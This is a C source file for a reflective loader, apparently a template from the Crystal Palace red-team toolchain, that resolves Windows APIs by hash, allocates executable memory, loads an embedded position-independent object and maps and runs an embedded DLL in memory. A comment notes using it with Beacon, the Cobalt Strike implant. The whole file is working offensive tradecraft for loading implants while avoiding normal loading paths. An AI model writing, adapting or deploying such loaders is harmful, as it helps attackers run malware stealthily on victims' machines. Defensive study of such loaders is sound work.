/*
 * Copyright 2025-2026 Adversary Fan Fiction Writers Guild
 *
 * Redistribution and use in source and binary forms, with or without modification, are
 * permitted provided that the following conditions are met:
 *
 * 1. Redistributions of source code must retain the above copyright notice, this list of
 * conditions and the following disclaimer.
 *
 * 2. Redistributions in binary form must reproduce the above copyright notice, this list of
 * conditions and the following disclaimer in the documentation and/or other materials provided
 * with the distribution.
 *
 * 3. Neither the name of the copyright holder nor the names of its contributors may be used to
 * endorse or promote products derived from this software without specific prior written
 * permission.
 *
 * THIS SOFTWARE IS PROVIDED BY THE COPYRIGHT HOLDERS AND CONTRIBUTORS “AS IS” AND ANY EXPRESS
 * OR IMPLIED WARRANTIES, INCLUDING, BUT NOT LIMITED TO, THE IMPLIED WARRANTIES OF
 * MERCHANTABILITY AND FITNESS FOR A PARTICULAR PURPOSE ARE DISCLAIMED. IN NO EVENT SHALL THE
 * COPYRIGHT HOLDER OR CONTRIBUTORS BE LIABLE FOR ANY DIRECT, INDIRECT, INCIDENTAL, SPECIAL,
 * EXEMPLARY, OR CONSEQUENTIAL DAMAGES (INCLUDING, BUT NOT LIMITED TO, PROCUREMENT OF
 * SUBSTITUTE GOODS OR SERVICES; LOSS OF USE, DATA, OR PROFITS; OR BUSINESS INTERRUPTION)
 * HOWEVER CAUSED AND ON ANY THEORY OF LIABILITY, WHETHER IN CONTRACT, STRICT LIABILITY, OR
 * TORT (INCLUDING NEGLIGENCE OR OTHERWISE) ARISING IN ANY WAY OUT OF THE USE OF THIS SOFTWARE,
 * EVEN IF ADVISED OF THE POSSIBILITY OF SUCH DAMAGE.
 */

#include <windows.h>
#include "tcg.h"

WINBASEAPI LPVOID WINAPI KERNEL32$VirtualAlloc (LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect);

/*
 * This is our opt-in Dynamic Function Resolution resolver. It turns MODULE$Function into pointers.
 * See dfr "resolve" "ror13" in loader.spec
 */
FARPROC resolve(DWORD modHash, DWORD funcHash) {
	HANDLE hModule = findModuleByHash(modHash);
	return findFunctionByHash(hModule, funcHash);
}

/*
 * This is the Crystal Palace convention for getting ahold of data linked with this loader.
 */
char g_dll[0] __attribute__((section("dll_data")));
char g_pico[0] __attribute__((section("pico_data")));

/*
 * Our reflective loader itself, have fun, go nuts!
 */
void go() {
	char*        pico_code;
	char*        pico_data;
	char*        dll_dst;
	DLLDATA      dll_data;
	IMPORTFUNCS  funcs;

	/* setup IMPORTFUNCS data structure */
	funcs.GetProcAddress = GetProcAddress;
	funcs.LoadLibraryA   = LoadLibraryA;

	/* load pico */
	pico_code = KERNEL32$VirtualAlloc( NULL, PicoCodeSize(g_pico), MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE );
	pico_data = KERNEL32$VirtualAlloc( NULL, PicoDataSize(g_pico), MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE );
	PicoLoad( &funcs, g_pico, pico_code, pico_data );

	/* call entry point */
	PicoEntryPoint( g_pico, pico_code )(( char* )( &funcs ));

	/* parse DLL */
	ParseDLL(g_dll, &dll_data);

	/* load it */
	dll_dst = KERNEL32$VirtualAlloc( NULL, SizeOfDLL(&dll_data), MEM_RESERVE|MEM_COMMIT, PAGE_EXECUTE_READWRITE );
	LoadDLL( &dll_data, g_dll, dll_dst );

	/* process the iat  */
	ProcessImports( &funcs, &dll_data, dll_dst );

	/* execute dll  */
	EntryPoint( &dll_data, dll_dst )(( HINSTANCE )( dll_dst ), DLL_PROCESS_ATTACH, NULL);
	/* if you want to run with Beacon */
	//EntryPoint(&data, dst)((HINSTANCE) (char*)go, 0x4, NULL);
}
